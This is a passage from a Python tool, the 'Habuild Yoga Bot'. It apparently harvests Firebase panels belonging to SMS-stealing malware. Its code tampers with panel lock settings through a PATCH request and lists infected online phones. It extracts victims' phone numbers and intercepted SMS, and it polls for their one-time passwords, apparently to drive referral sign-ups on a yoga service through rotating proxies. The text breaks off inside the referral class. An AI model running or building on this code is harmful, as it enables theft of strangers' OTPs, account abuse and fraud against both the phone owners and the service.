#!/usr/bin/env python3
"""
Habuild Yoga Bot - single file build.

Run:      python3 habuild_yoga.py
Requires: pip install aiohttp requests

Env (optional overrides):
  BOT_TOKEN, ADMIN_CHAT_ID, DATA_DIR
"""

import asyncio
import base64
import html
import json
import os
import random
import re
import sys
import threading
import time
import traceback
import uuid
from collections import Counter
from typing import Dict, List, Optional, Set, Tuple
from urllib.parse import parse_qs, urlparse

try:
    import aiohttp
    import requests
except ImportError:
    print("Missing deps. Install:  pip install aiohttp requests")
    sys.exit(1)


# ============================================================
#  ENGINE
# ============================================================

TIMEOUT              = 25
OTP_POLL_INTERVAL    = 3
OTP_MAX_ATTEMPTS     = 15
FIREBASE_FILE        = "l.txt"
PROXY_FILE           = "proxies.txt"
DEFAULT_WORKERS      = 2
FIXED_REFER_CODE     = ""

FB_CONCURRENCY       = 16
FB_TABLE_TIMEOUT     = 25
FB_READ_DEADLINE     = 70
FB_SOCK_READ         = 15
FB_CONNECT           = 8
FB_BODY_CAP          = 10 * 1024 * 1024
FB_MSG_LIMIT         = 30
FB_DEVICE_SEM        = 40
FB_PANEL_EXTRACT     = 4
FB_MAX_ONLINE        = 500
FB_MAX_NUM_DEVICES   = 3
FB_NAME_CAP          = 8

class C:
    _on = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
    RESET = "\033[0m" if _on else ""
    BOLD = "\033[1m" if _on else ""
    DIM = "\033[2m" if _on else ""
    RED = "\033[31m" if _on else ""
    GREEN = "\033[32m" if _on else ""
    YELLOW = "\033[33m" if _on else ""
    CYAN = "\033[36m" if _on else ""
    MAGENTA = "\033[35m" if _on else ""


def _p(text=""):
    try:
        print(text, flush=True)
    except UnicodeEncodeError:
        print(text.encode("ascii", "replace").decode("ascii"), flush=True)


print_lock = threading.Lock()
stats = {"success": 0, "failed": 0, "scanned": 0, "online": 0, "numbers": 0}
stats_lock = threading.Lock()


def log(msg):
    with print_lock:
        _p(msg)


def ok(msg):   _p(C.GREEN + "  ✓ " + C.RESET + msg)
def info(msg): _p(C.CYAN + "  • " + C.RESET + msg)
def warn(msg): _p(C.YELLOW + "  ! " + C.RESET + msg)
def fail(msg): _p(C.RED + "  ✗ " + C.RESET + msg)
def hr():      _p(C.DIM + "  " + "─" * 54 + C.RESET)


def _visible_len(text: str) -> int:
    return len(re.sub(r"\033\[[0-9;]*m", "", text))


def _clock(secs: float) -> str:
    secs = max(0, int(secs))
    return f"{secs // 60:02d}:{secs % 60:02d}"


class ProgressBar:

    def __init__(self, total: int, label: str, icon: str = "", width: int = 26):
        self.total = max(1, int(total))
        self.label = label
        self.icon = icon
        self.width = width
        self.done = 0
        self.extra = ""
        self.t0 = time.time()
        self.live = bool(getattr(sys.stdout, "isatty", lambda: False)())
        self._ticker: Optional[asyncio.Task] = None
        self._finished = False
        self._last_line = ""

    def _line(self) -> str:
        frac = self.done / self.total
        filled = int(round(self.width * frac))
        bar = ("█" * filled + C.DIM + "░" * (self.width - filled) + C.RESET + C.CYAN)
        pct = int(frac * 100)
        elapsed = _clock(time.time() - self.t0)
        rate = self.done / max(0.01, time.time() - self.t0)
        eta = ""
        if 0 < self.done < self.total and rate > 0:
            eta = f"  eta {_clock((self.total - self.done) / rate)}"
        extra = f"  {self.extra}" if self.extra else ""
        head = f"{self.icon} " if self.icon else ""
        return (f"  {head}{C.BOLD}{self.label}{C.RESET}  {bar}  "
                f"{C.CYAN}{pct:>3}%{C.RESET}  {self.done}/{self.total}{extra}  "
                f"{C.DIM}⏱ {elapsed}{eta}{C.RESET}")

    def render(self, force: bool = False):
        line = self._line()
        if self.live:
            if not force and line == self._last_line:
                return
            self._last_line = line
            pad = max(0, 108 - _visible_len(line))
            sys.stdout.write("\r" + line + " " * pad)
            sys.stdout.flush()
        else:
            if not force and self.done == getattr(self, "_printed_done", -1):
                return
            self._printed_done = self.done
            _p(line)

    def start(self, extra: str = ""):
        self.extra = extra
        self.t0 = time.time()
        self.render(force=True)
        if self.live:
            try:
                self._ticker = asyncio.get_running_loop().create_task(self._tick())
            except RuntimeError:
                self._ticker = None

    async def _tick(self):
        while not self._finished:
            await asyncio.sleep(0.4)
            if not self._finished:
                self.render()

    def set(self, done: int, extra: Optional[str] = None):
        self.done = min(int(done), self.total)
        if extra is not None:
            self.extra = extra
        self.render()

    def above(self, text: str):
        if self.live:
            sys.stdout.write("\r" + " " * 110 + "\r")
            sys.stdout.flush()
            _p(text)
            self._last_line = ""
            self.render(force=True)
        else:
            _p(text)

    def finish(self, extra: Optional[str] = None):
        self._finished = True
        if self._ticker is not None:
            self._ticker.cancel()
            self._ticker = None
        self.done = self.total
        if extra is not None:
            self.extra = extra
        self.icon = ""
        self.render(force=True)
        if self.live:
            sys.stdout.write("\n")
            sys.stdout.flush()
        _p("")


def is_rotate_proxy(url: str) -> bool:
    u = (url or "").strip()
    if not u:
        return False
    if "://" in u:
        u = u.split("://", 1)[1]
    if "@" in u:
        user = u.split("@", 1)[0].split(":", 1)[0].lower()
        if "rotate" in user:
            return True
    return False


def _normalize_proxy(line: str) -> str:
    line = line.strip()
    if "://" in line:
        return line
    parts = line.split(":")
    if len(parts) == 2:
        return "http://" + line
    host_re = re.compile(r"[A-Za-z0-9][A-Za-z0-9.\-]*")
    port_re = re.compile(r"\d{2,5}")
    if len(parts) == 4:
        a, b, c, d = parts
        if port_re.fullmatch(b) and host_re.fullmatch(a):
            return f"http://{c}:{d}@{a}:{b}"
        if port_re.fullmatch(d) and host_re.fullmatch(c):
            return f"http://{a}:{b}@{c}:{d}"
    return "http://" + line


def load_proxies(path: str) -> List[str]:
    if not os.path.exists(path):
        warn(f"proxy file not found: {path} — running without proxies")
        return []
    out = []
    with open(path, encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(_normalize_proxy(line))
    return out


class ProxyPool:
    def __init__(self, window: int = 10):
        self.lock = threading.RLock()
        self.all: List[str] = []
        self.window = max(1, int(window or 10))
        self.active: List[str] = []
        self.bad: Set[str] = set()
        self.pos = 0
        self.rr = 0

    def set_all(self, proxies: List[str], window: Optional[int] = None):
        with self.lock:
            if window is not None:
                self.window = max(1, int(window))
            seen = set()
            clean = []
            for p in proxies or []:
                p = (p or "").strip()
                if p and p not in seen:
                    seen.add(p)
                    clean.append(p)
            self.all = clean
            self.bad = set()
            self.active = []
            self.pos = 0
            self.rr = 0
            self._refill()

    def set_window(self, n: int):
        with self.lock:
            self.window = max(1, int(n))
            self.active = []
            self._refill()

    def _refill(self):
        if not self.all:
            self.active = []
            return
        rot = [p for p in self.all if is_rotate_proxy(p)]
        if rot:
            self.active = rot
            return
        n = len(self.all)
        if len(self.bad) >= n:
            self.bad.clear()
        tries = 0
        limit = n * 2 + len(self.active)
        while len(self.active) < self.window and tries < limit:
            p = self.all[self.pos % n]
            self.pos = (self.pos + 1) % n
            tries += 1
            if p in self.active or p in self.bad:
                continue
            self.active.append(p)

    def rotate(self) -> List[str]:
        with self.lock:
            if not self.all:
                return []
            self.active = []
            self._refill()
            return list(self.active)

    def add(self, proxies: List[str]):
        with self.lock:
            merged = list(self.all) + [p for p in (proxies or []) if p]
            self.set_all(merged)

    def pick(self) -> Optional[str]:
        with self.lock:
            if not self.all:
                return None
            if not self.active:
                self._refill()
            if not self.active:
                return None
            p = self.active[self.rr % len(self.active)]
            self.rr += 1
            return p

    def mark_bad(self, url: Optional[str]):
        if not url:
            return
        if is_rotate_proxy(url):
            return
        with self.lock:
            if url not in self.all:
                return
            self.bad.add(url)
            if url in self.active:
                self.active.remove(url)
            self._refill()

    def has_any(self) -> bool:
        return bool(self.all)

    def info(self) -> dict:
        with self.lock:
            return {
                "total": len(self.all),
                "active": len(self.active),
                "window": self.window,
                "bad": len(self.bad),
                "rotating": len([p for p in self.all if is_rotate_proxy(p)]),
                "active_list": list(self.active),
            }


POOL = ProxyPool(window=10)


def pick_proxy():
    url = POOL.pick()
    if not url:
        return None
    return {"http": url, "https": url}


def reset_stats():
    with stats_lock:
        for k in stats:
            stats[k] = 0


def set_refer_code(code: str):
    global FIXED_REFER_CODE
    FIXED_REFER_CODE = (code or "").strip()
    return FIXED_REFER_CODE


FB_ROOT_TABLES = ("clients", "devices", "All_User", "users", "registeredDevices")
ONLINE_VALUES: Set[str] = {"online", "true", "1", "connected", "active", "yes"}
PHONE_PATTERNS = [
    (re.compile(r'(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})', re.I), 15),
    (re.compile(r'(?<!\d)(?:\+?91[\s-]?)?([6-9]\d{9})(?!\d)'), 5),
]
OTP_REGEX = re.compile(r'(?<!\d)(\d{4,7})(?!\d)')
_CMD_KEYS = {
    "command", "commands", "messageText", "isSended", "isSent",
    "sendSms", "send_sms", "action", "smsCommand", "webhookEvent",
}
_FB_LOCK_FLAGS = ("locked", "accessLock", "only_owner_view", "block_sms",
                  "sms_blocked", "dummy_only", "public_decoy")
_FB_FAKE_CID_RE = re.compile(r"(fake|decoy|dummy|test_ping|testping|__test|ping__|system_alert)", re.I)
_FB_PIN_KEY_RE = re.compile(r"pin|zzzz|admin_system|notification|system_alert|msg_box", re.I)
_FB_PIN_FLAGS = ("isPinned", "__pinned", "pinned", "is_pin", "is_pinned")
_FB_JUNK_TYPES = {"pinned", "pin", "ad", "promo", "advert", "spam"}
_FB_AD_SENDER_RE = re.compile(r"(panel|otpverse|otp_verse|admin|bot|hack|sms_app)", re.I)
_FB_OTP_WORD_RE = re.compile(r"\botp\b|one[- ]time password|verification code|is your .{0,14}code|passcode", re.I)
_FB_NOISE_RE = re.compile(
    r"missed call from|sent rs|rrn|a/c|credited|debited|paid to|paid from"
    r"|sent to|received from|\bupi\b|imps|neft|balance|recharge of|"
    r"gift card|bill|withdraw|account\(", re.I)
_FB_PUSH_CHARS = "-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz"


def _fb_is_fake_cid(cid) -> bool:
    return bool(_FB_FAKE_CID_RE.search(str(cid or "")))


def _fb_rec_poisoned(dev) -> bool:
    if not isinstance(dev, dict):
        return False
    vals = [str(v) for v in dev.values() if isinstance(v, str) and len(v) > 3]
    if len(vals) < 5:
        return False
    top = max(set(vals), key=vals.count)
    return vals.count(top) >= max(5, len(vals) // 2) and ("@" in top or "http" in top)


def _fb_is_online(dev: dict) -> bool:
    for field in ("status", "online", "isOnline", "connected", "isActive", "active"):
        raw = dev.get(field)
        if raw is None:
            continue
        if isinstance(raw, bool):
            return raw
        if isinstance(raw, int):
            return raw == 1
        s = str(raw).lower().strip()
        if s in ONLINE_VALUES:
            return True
        if s:
            return False
    return False


def _fb_is_command_dict(d) -> bool:
    return isinstance(d, dict) and bool(_CMD_KEYS.intersection(d.keys()))


def _fb_clean_phone(raw) -> Optional[str]:
    if not raw:
        return None
    digits = re.sub(r"\D", "", str(raw))
    if digits.startswith("91") and len(digits) == 12:
        digits = digits[2:]
    return digits if len(digits) == 10 and digits[0] in "6789" else None


_PHONE_KEYS = ("mobNo", "mob", "phoneNumber", "phone", "number", "mobile",
               "cleanPhone", "cleanNumber", "rawNumber", "phone1", "phone2",
               "sim1Number", "sim2Number", "sim1_number", "sim2_number",
               "recoveredPhone", "registeredPhone", "userPhone")


def _fb_phones_from_device(dev: dict) -> List[str]:
    if not isinstance(dev, dict):
        return []
    found: List[str] = []

    def _add(val):
        p = _fb_clean_phone(val)
        if p and p not in found:
            found.append(p)

    sims = (dev.get("sims") or dev.get("sim_cards") or dev.get("simInfo")
            or dev.get("simCardInfo") or dev.get("simList") or [])
    if isinstance(sims, dict):
        sims = list(sims.values())
    if isinstance(sims, list):
        for sim in sims[:3]:
            if isinstance(sim, dict):
                for k in ("phoneNumber", "phone", "number", "mobNo", "mob", "mobile", "cleanPhone"):
                    _add(sim.get(k))

    for sf in ("sim1", "sim2", "sim_1", "sim_2", "simSlot1", "simSlot2", "simSlot0", "sim0"):
        sv = dev.get(sf)
        if isinstance(sv, dict):
            for k in ("phoneNumber", "phone", "number", "mobNo", "mob", "mobile", "cleanPhone"):
                _add(sv.get(k))
        elif sv:
            _add(sv)

    if _fb_is_command_dict(dev):
        return found
    for k in _PHONE_KEYS:
        _add(dev.get(k))
    for subk in ("info", "device_info", "client", "profile", "data", "deviceInfo"):
        sub = dev.get(subk)
        if isinstance(sub, dict) and not _fb_is_command_dict(sub):
            for k in _PHONE_KEYS[:7]:
                _add(sub.get(k))
    return found


def _fb_dev_model(dev: dict) -> str:
    return str(dev.get("modelName") or dev.get("model") or dev.get("deviceModel") or "").strip()


def _fb_get_battery(dev: dict) -> Optional[int]:
    for key in ("battery", "batteryLevel", "battery_level", "batteryPercentage", "bat", "level"):
        val = dev.get(key)
        if val is not None:
            digits = re.sub(r"\D", "", str(val))
            if digits:
                pct = int(digits)
                if 0 <= pct <= 100:
                    return pct
    return None


def _fb_msg_parts(k, msg) -> Tuple[str, str]:
    if isinstance(msg, str):
        return msg, ""
    if not isinstance(msg, dict):
        return "", ""
    text = str(msg.get("body") or msg.get("message") or msg.get("text") or
               msg.get("content") or msg.get("msg") or msg.get("sms") or
               msg.get("data") or msg.get("messageBody") or msg.get("msgBody") or
               msg.get("smsbody") or msg.get("smsBody") or "")
    sender = str(msg.get("sender") or msg.get("address") or msg.get("from") or
                 msg.get("originator") or msg.get("source") or "")
    return text, sender


def _fb_msg_is_junk(k, msg, text, sender) -> bool:
    if _FB_PIN_KEY_RE.search(str(k or "")):
        return True
    if isinstance(msg, dict):
        for f in _FB_PIN_FLAGS:
            if msg.get(f):
                return True
        if str(msg.get("type", "")).lower() in _FB_JUNK_TYPES:
            return True
    snd = (sender or "").strip()
    if snd.startswith("@"):
        return True
    if snd and "-" not in snd and _FB_AD_SENDER_RE.search(snd):
        return True
    t = (text or "").strip()
    if t:
        if "@@" in t or re.match(r"^\s*@\w+", t):
            return True
        if _FB_AD_SENDER_RE.search(t[:40]) and "@" in t:
            return True
    return False


def _fb_phones_from_messages(msgs, max_phones: int = 2) -> List[str]:
    counts: Counter = Counter()
    if isinstance(msgs, dict):
        items = list(msgs.items())
    elif isinstance(msgs, list):
        items = list(enumerate(msgs))
    else:
        items = []
    for k, msg in items:
        if not isinstance(msg, (dict, str)):
            continue
        text, sender = _fb_msg_parts(k, msg)
        if not text or _fb_msg_is_junk(k, msg, text, sender):
            continue
        if _FB_OTP_WORD_RE.search(text) or _FB_NOISE_RE.search(text):
            continue
        for pat, score in PHONE_PATTERNS:
            for num in pat.findall(text):
                p = _fb_clean_phone(num)
                if p:
                    counts[p] += score
    if not counts:
        return []
    out: List[str] = []
    for p, score in counts.most_common(max_phones):
        if not out or (score >= 25 and p not in out):
            out.append(p)
    return out


def _fb_extract_otp(text: str) -> Optional[str]:
    for m in OTP_REGEX.findall(text or ""):
        return m
    return None


def _fb_numeric_epoch(val) -> Optional[float]:
    if val is None or val == "":
        return None
    try:
        ts = float(str(val).strip())
    except (TypeError, ValueError):
        return None
    if ts > 1e11:
        ts /= 1000.0
    return ts if 1e8 < ts < 2.5e9 else None


def _fb_key_epoch(key) -> Optional[float]:
    k = str(key or "")
    if len(k) < 8:
        return None
    ms = 0
    for c in k[:8]:
        i = _FB_PUSH_CHARS.find(c)
        if i < 0:
            return None
        ms = ms * 64 + i
    ts = ms / 1000.0
    return ts if 1e8 < ts < 2.5e9 else None


def _msg_sort_key(k):
    try:
        return (0, int(k))
    except (ValueError, TypeError):
        return (1, str(k))


def _fb_msg_epoch(k, v) -> Optional[float]:
    raw = None
    if isinstance(v, dict):
        raw = v.get("date") or v.get("timestamp") or v.get("time") or v.get("created_at")
    epoch = _fb_numeric_epoch(raw)
    if epoch is None:
        epoch = _fb_numeric_epoch(k) or _fb_key_epoch(k)
    return epoch


def _fb_find_latest_otp_ts(msgs: dict) -> Optional[float]:
    if not isinstance(msgs, dict):
        return None
    latest = None
    for k, v in msgs.items():
        if not isinstance(v, (dict, str)):
            continue
        text, _sender = _fb_msg_parts(k, v)
        if not _fb_extract_otp(text):
            continue
        if isinstance(v, dict) and _fb_msg_is_junk(k, v, text, _sender):
            continue
        if _FB_NOISE_RE.search(text):
            continue
        ts = _fb_msg_epoch(k, v)
        if ts is not None and (latest is None or ts > latest):
            latest = ts
    return latest


def _fb_find_newest_otp(msgs: dict, not_before_ms: int = 0) -> Optional[str]:
    if not isinstance(msgs, dict) or not msgs:
        return None
    for k in sorted(msgs.keys(), key=_msg_sort_key, reverse=True):
        v = msgs[k]
        text, sender = _fb_msg_parts(k, v)
        if not text or _fb_msg_is_junk(k, v, text, sender):
            continue
        epoch = _fb_msg_epoch(k, v)
        if not_before_ms and epoch is not None and epoch * 1000 < (not_before_ms - 30000):
            continue
        if _FB_NOISE_RE.search(text):
            continue
        otp = _fb_extract_otp(text)
        if otp:
            return otp
    return None


def extract_otp_from_messages(device_messages, trigger_time_ms):
    return _fb_find_newest_otp(device_messages, not_before_ms=trigger_time_ms or 0)


_FB_DOMAIN_RE = re.compile(
    r"(?<![a-z0-9-])"
    r"([a-z0-9][a-z0-9._-]{1,62}?)"
    r"\.(firebaseio\.com|firebasedatabase\.app)\b",
    re.IGNORECASE,
)
_HOST_OK_RE = re.compile(r"^[a-z0-9][a-z0-9._-]{1,62}$")
_REGION_RE = re.compile(
    r"^(?:us|asia|europe|australia|southamerica|northamerica|me|africa)"
    r"-(?:central|east|west|northeast|southeast|south)\d$",
    re.IGNORECASE,
)
_NOISE_PREFIX = ("your", "example", "test-project-id", "placeholder", "xxxproject")
_B64_QUERY_RE = re.compile(r"[?&]s=([A-Za-z0-9_\-+/=]{8,2048})")


def _fb_canonical(host_part: str, domain: str) -> Optional[str]:
    host = host_part.lower().strip(".-")
    if not host or not _HOST_OK_RE.match(host):
        return None
    if host.startswith(_NOISE_PREFIX) or _REGION_RE.match(host):
        return None
    domain = domain.lower()
    if domain == "firebaseio.com" and "." in host:
        host = host.split(".")[-1]
    elif domain == "firebasedatabase.app" and host.count(".") > 1:
        host = ".".join(host.split(".")[-2:])
    if ".." in host or host.endswith("."):
        return None
    if not (4 <= len(host.split(".")[0]) <= 40):
        return None
    if domain == "firebasedatabase.app":
        return f"https://{host}.firebasedatabase.app"
    return f"https://{host}.firebaseio.com"


def _fb_mine_line(text: str) -> List[str]:
    seen: Set[str] = set()
    out: List[str] = []
    for m in _FB_DOMAIN_RE.finditer(text):
        url = _fb_canonical(m.group(1), m.group(2))
        if url and url not in seen:
            seen.add(url)
            out.append(url)
    for m in _B64_QUERY_RE.finditer(text):
        token = m.group(1)
        token += "=" * ((4 - len(token) % 4) % 4)
        try:
            decoded = base64.b64decode(token, validate=False).decode("utf-8", "ignore")
            for inner in _fb_mine_line(decoded):
                if inner not in seen:
                    seen.add(inner)
                    out.append(inner)
        except Exception:
            pass
    return out


def parse_firebase_link(link: str) -> Optional[str]:
    link = link.strip()
    if "#" in link:
        link = link.split("#", 1)[0].strip()
    if not link:
        return None
    if link.startswith(("http://", "https://")) and (
        "firebaseio.com" in link or "firebasedatabase.app" in link
    ):
        return link.rstrip("/") + "/"
    parsed = urlparse(link)
    qs = parse_qs(parsed.query)
    encoded = qs.get("s", [None])[0]
    if encoded:
        try:
            encoded += "=" * (-len(encoded) % 4)
            decoded = base64.b64decode(encoded).decode("utf-8").split("|")[0].strip()
            if "firebaseio.com" in decoded or "firebasedatabase.app" in decoded:
                return decoded.rstrip("/") + "/"
        except Exception:
            pass
    mined = _fb_mine_line(link)
    if mined:
        return mined[0].rstrip("/") + "/"
    return None


async def _get_json(session: aiohttp.ClientSession, url: str,
                    timeout: float = FB_TABLE_TIMEOUT,
                    sock_read: float = FB_SOCK_READ,
                    cap: int = FB_BODY_CAP) -> Tuple[str, object, Optional[int]]:
    t0 = time.time()
    lat = None
    try:
        async with session.get(
            url,
            timeout=aiohttp.ClientTimeout(total=timeout, connect=min(FB_CONNECT, timeout),
                                          sock_read=min(sock_read, timeout)),
            ssl=False,
        ) as r:
            lat = round((time.time() - t0) * 1000)
            if r.status == 200:
                buf = bytearray()
                async for piece in r.content.iter_chunked(65536):
                    buf += piece
                    if len(buf) > cap:
                        return "huge", None, lat
                try:
                    return "ok", json.loads(buf), lat
                except Exception:
                    return "fail", None, lat
            if r.status in (401, 403):
                return "auth", None, lat
            return "fail", None, lat
    except asyncio.CancelledError:
        raise
    except asyncio.TimeoutError:
        return "timeout", None, lat
    except Exception:
        return "fail", None, lat


async def _get_dict(session: aiohttp.ClientSession, url: str,
                    timeout: float = 12, sock_read: float = 15) -> Optional[dict]:
    kind, data, _lat = await _get_json(session, url, timeout=timeout, sock_read=sock_read)
    if kind == "ok" and isinstance(data, dict) and data:
        return data
    return None


async def _fb_unlock_panel(base: str, session: aiohttp.ClientSession,
                           timeout: float = 8) -> Tuple[bool, bool]:
    base = base.rstrip("/")
    try:
        async with session.get(f"{base}/admin_settings.json",
                               timeout=aiohttp.ClientTimeout(total=timeout), ssl=False) as r:
            if r.status == 200:
                d = await r.json(content_type=None)
                flags = {k: True for k in _FB_LOCK_FLAGS if isinstance(d, dict) and d.get(k)}
                if not flags:
                    return True, False
            elif r.status in (401, 403):
                flags = {k: True for k in _FB_LOCK_FLAGS}
            else:
                return True, False
        async with session.patch(f"{base}/admin_settings.json",
                                 json={k: False for k in flags},
                                 timeout=aiohttp.ClientTimeout(total=timeout), ssl=False) as r:
            if r.status != 200:
                return False, False
        return True, True
    except asyncio.CancelledError:
        raise
    except Exception:
        return False, False


async def _fb_fetch_messages(base_url: str, device_id: str,
                             session: aiohttp.ClientSession,
                             limit: int = FB_MSG_LIMIT) -> dict:
    base = base_url.rstrip("/")
    for sp in ("messages", "sms", "inbox", "receivedSms"):
        q_url = f'{base}/{sp}/{device_id}.json?orderBy="$key"&limitToLast={limit}'
        data = await _get_dict(session, q_url, timeout=10)
        if data:
            return data
        data = await _get_dict(session, f"{base}/{sp}/{device_id}.json", timeout=10)
        if data:
            return data
    return {}


def _dead(url: str, reason: str, lat: Optional[int]) -> dict:
    return {"url": url, "ok": False, "status": "dead", "online": 0,
            "total": 0, "names": [], "latency": lat, "reason": reason}


async def _scan_inner(session: aiohttp.ClientSession, url: str, deadline: float) -> dict:
    base = url.rstrip("/")
    unlocked = False
    last_lat: Optional[int] = None
    last_kind = None

    while True:
        data = None
        huge = False
        auth = False
        for tbl in FB_ROOT_TABLES:
            if time.time() > deadline:
                return _dead(url, "TIMEOUT", last_lat)
            kind, payload, lat = await _get_json(session, f"{base}/{tbl}.json")
            if lat is not None:
                last_lat = lat
            last_kind = kind
            if kind == "ok" and isinstance(payload, dict) and payload:
                data = payload
                break
            if kind == "huge":
                huge = True
                break
            if kind == "auth":
                auth = True
                break
        if auth and not unlocked:
            unlocked = True
            _ok, changed = await _fb_unlock_panel(base, session)
            if changed:
                continue
            return _dead(url, "AUTH_DENIED", last_lat)
        break

    if huge:
        return {"url": url, "ok": True, "status": "huge", "online": 0,
                "total": 0, "names": [], "latency": last_lat}
    if data is None:
        if last_kind == "timeout":
            return _dead(url, "READ_TIMEOUT", last_lat)
        if last_kind == "fail" or last_lat is None:
            return _dead(url, "NETWORK_ERROR", last_lat)
        return {"url": url, "ok": True, "status": "empty", "online": 0,
                "total": 0, "names": [], "latency": last_lat}

    online = 0
    names: List[str] = []
    for dev_id, dev in data.items():
        if not isinstance(dev, dict):
            continue
        if _fb_is_fake_cid(dev_id) or _fb_rec_poisoned(dev):
            continue
        if _fb_is_online(dev):
            online += 1
            if len(names) < FB_NAME_CAP:
                names.append(_fb_dev_model(dev) or dev_id[:10])
    status = "live" if online > 0 else "idle"
    return {"url": url, "ok": True, "status": status, "online": online,
            "total": len(data), "names": names, "latency": last_lat}


async def scan_panel(session: aiohttp.ClientSession, url: str,
                     sem: asyncio.Semaphore) -> dict:
    async with sem:
        deadline = time.time() + FB_READ_DEADLINE
        try:
            return await asyncio.wait_for(
                _scan_inner(session, url, deadline), timeout=FB_READ_DEADLINE + 3)
        except asyncio.TimeoutError:
            return _dead(url, "TIMEOUT", None)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            if os.environ.get("HY_DEBUG"):
                import traceback
                traceback.print_exc()
            return _dead(url, f"NETWORK_ERROR:{type(e).__name__}", None)


async def run_scan(panel_urls: List[str], on_done=None) -> List[dict]:
    sem = asyncio.Semaphore(FB_CONCURRENCY)
    connector = aiohttp.TCPConnector(limit=FB_CONCURRENCY * 2, ssl=False)
    results: List[Optional[dict]] = [None] * len(panel_urls)
    done = 0
    lock = asyncio.Lock()

    async with aiohttp.ClientSession(connector=connector) as session:
        async def _one(i: int, u: str):
            nonlocal done
            res = await scan_panel(session, u, sem)
            results[i] = res
            async with lock:
                done += 1
                if on_done is not None:
                    try:
                        on_done(done, len(panel_urls), res)
                    except Exception:
                        pass

        await asyncio.gather(*[_one(i, u) for i, u in enumerate(panel_urls)])
    return [r for r in results if r is not None]


async def extract_panel(panel_url: str) -> Tuple[List[Tuple], int, str]:
    base = panel_url.rstrip("/")
    connector = aiohttp.TCPConnector(limit=FB_DEVICE_SEM, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:

        async def _read_root() -> Tuple[Optional[str], Optional[dict], str]:
            unlocked = False
            while True:
                for tbl in FB_ROOT_TABLES:
                    kind, data, _lat = await _get_json(session, f"{base}/{tbl}.json")
                    if kind == "ok" and isinstance(data, dict) and data:
                        return tbl, data, "ok"
                    if kind == "huge":
                        return None, None, "huge"
                    if kind == "auth" and not unlocked:
                        unlocked = True
                        _ok, changed = await _fb_unlock_panel(base, session)
                        if changed:
                            break
                        return None, None, "auth"
                else:
                    return None, None, "empty"

        root_key, data, why = await _read_root()
        if why == "huge":
            return [], 0, "HUGE"
        if not data:
            return [], 0, "NO_DATA"

        online_devs = {
            d: v for d, v in data.items()
            if isinstance(v, dict)
            and not _fb_is_fake_cid(d)
            and not _fb_rec_poisoned(v)
            and _fb_is_online(v)
        }
        total_online = len(online_devs)
        if total_online >= FB_MAX_ONLINE:
            return [], total_online, "SKIPPED"
        if not online_devs:
            return [], 0, "NO_ONLINE"

        anc_tasks = [
            _get_dict(session, f"{base}/{tbl}.json", timeout=12)
            for tbl in FB_ROOT_TABLES if tbl != root_key
        ]
        ancillary: List[dict] = []
        for res in await asyncio.gather(*anc_tasks, return_exceptions=True):
            if isinstance(res, dict) and res:
                ancillary.append(res)

        results: List[Tuple] = []
        seen_phones: Set[str] = set()
        spread: Dict[str, Set[str]] = {}
        dev_sem = asyncio.Semaphore(FB_DEVICE_SEM)

        async def _process(dev_id: str, dev: dict):
            async with dev_sem:
                model = _fb_dev_model(dev)
                batt = _fb_get_battery(dev)
                phones = _fb_phones_from_device(dev)
                if not phones:
                    for tbl in ancillary:
                        rec = tbl.get(dev_id)
                        if isinstance(rec, dict):
                            phones = _fb_phones_from_device(rec)
                            if phones:
                                break
                msgs_data = await _fb_fetch_messages(base, dev_id, session=session)
                otp_ts = None
                msg_ts = None
                if msgs_data:
                    if not phones:
                        phones = _fb_phones_from_messages(msgs_data, max_phones=2)
                    otp_ts = _fb_find_latest_otp_ts(msgs_data)
                    for k, v in msgs_data.items():
                        ts = _fb_msg_epoch(k, v)
                        if ts and (msg_ts is None or ts > msg_ts):
                            msg_ts = ts
                for p in phones:
                    spread.setdefault(p, set()).add(dev_id)
                    if p not in seen_phones:
                        seen_phones.add(p)
                        results.append((p, dev_id, otp_ts, msg_ts, model, batt))

        await asyncio.gather(*[_process(did, dev) for did, dev in online_devs.items()])

        if spread:
            results = [r for r in results if len(spread.get(r[0], ())) <= FB_MAX_NUM_DEVICES]

    def _sort_key(item):
        otp_ts, msg_ts = item[2], item[3]
        if otp_ts is not None:
            return (0, -otp_ts)
        if msg_ts is not None:
            return (1, -msg_ts)
        return (2, 0)

    results.sort(key=_sort_key)
    return results, total_online, "OK"


async def run_extract(panel_urls: List[str], on_done=None) -> List[Tuple]:
    out: List[Tuple] = []
    sem = asyncio.Semaphore(FB_PANEL_EXTRACT)
    lock = asyncio.Lock()
    done = 0
    total = len(panel_urls)

    async def _one(u: str):
        nonlocal done
        rows: List[Tuple] = []
        status = "ERROR"
        try:
            rows, _online, status = await extract_panel(u)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            warn(f"extract error on {u}: {e}")
        async with lock:
            for r in rows:
                p, dev_id, otp_ts, msg_ts, model, batt = r
                out.append((p, dev_id, otp_ts, msg_ts, u, model, batt))
            done += 1
            if on_done is not None:
                try:
                    on_done(done, total, rows, status)
                except Exception:
                    pass

    async def _worker(u: str):
        async with sem:
            await _one(u)

    await asyncio.gather(*[_worker(u) for u in panel_urls])
    return out


async def poll_for_otp_async(firebase_url: str, client_id: str,
                             trigger_time_ms: int) -> Optional[str]:
    connector = aiohttp.TCPConnector(limit=4, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        base = firebase_url.rstrip("/")
        for _ in range(OTP_MAX_ATTEMPTS):
            await asyncio.sleep(OTP_POLL_INTERVAL)
            for sp in ("messages", "sms", "inbox", "receivedSms"):
                url = f'{base}/{sp}/{client_id}.json?orderBy="$key"&limitToLast=20'
                data = await _get_dict(session, url, timeout=10)
                if data:
                    otp = extract_otp_from_messages(data, trigger_time_ms)
                    if otp:
                        return otp
    return None


class HabitYogaReferral:
    def __init__(self):
        self.fixed_refer_code = FIXED_REFER_CODE
        self.auth_url = "https://auth-service.habuild.in"
        self.base_headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 "
                          "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
            "Content-Type": "application/json",
            "Origin": "https://habit.yoga",
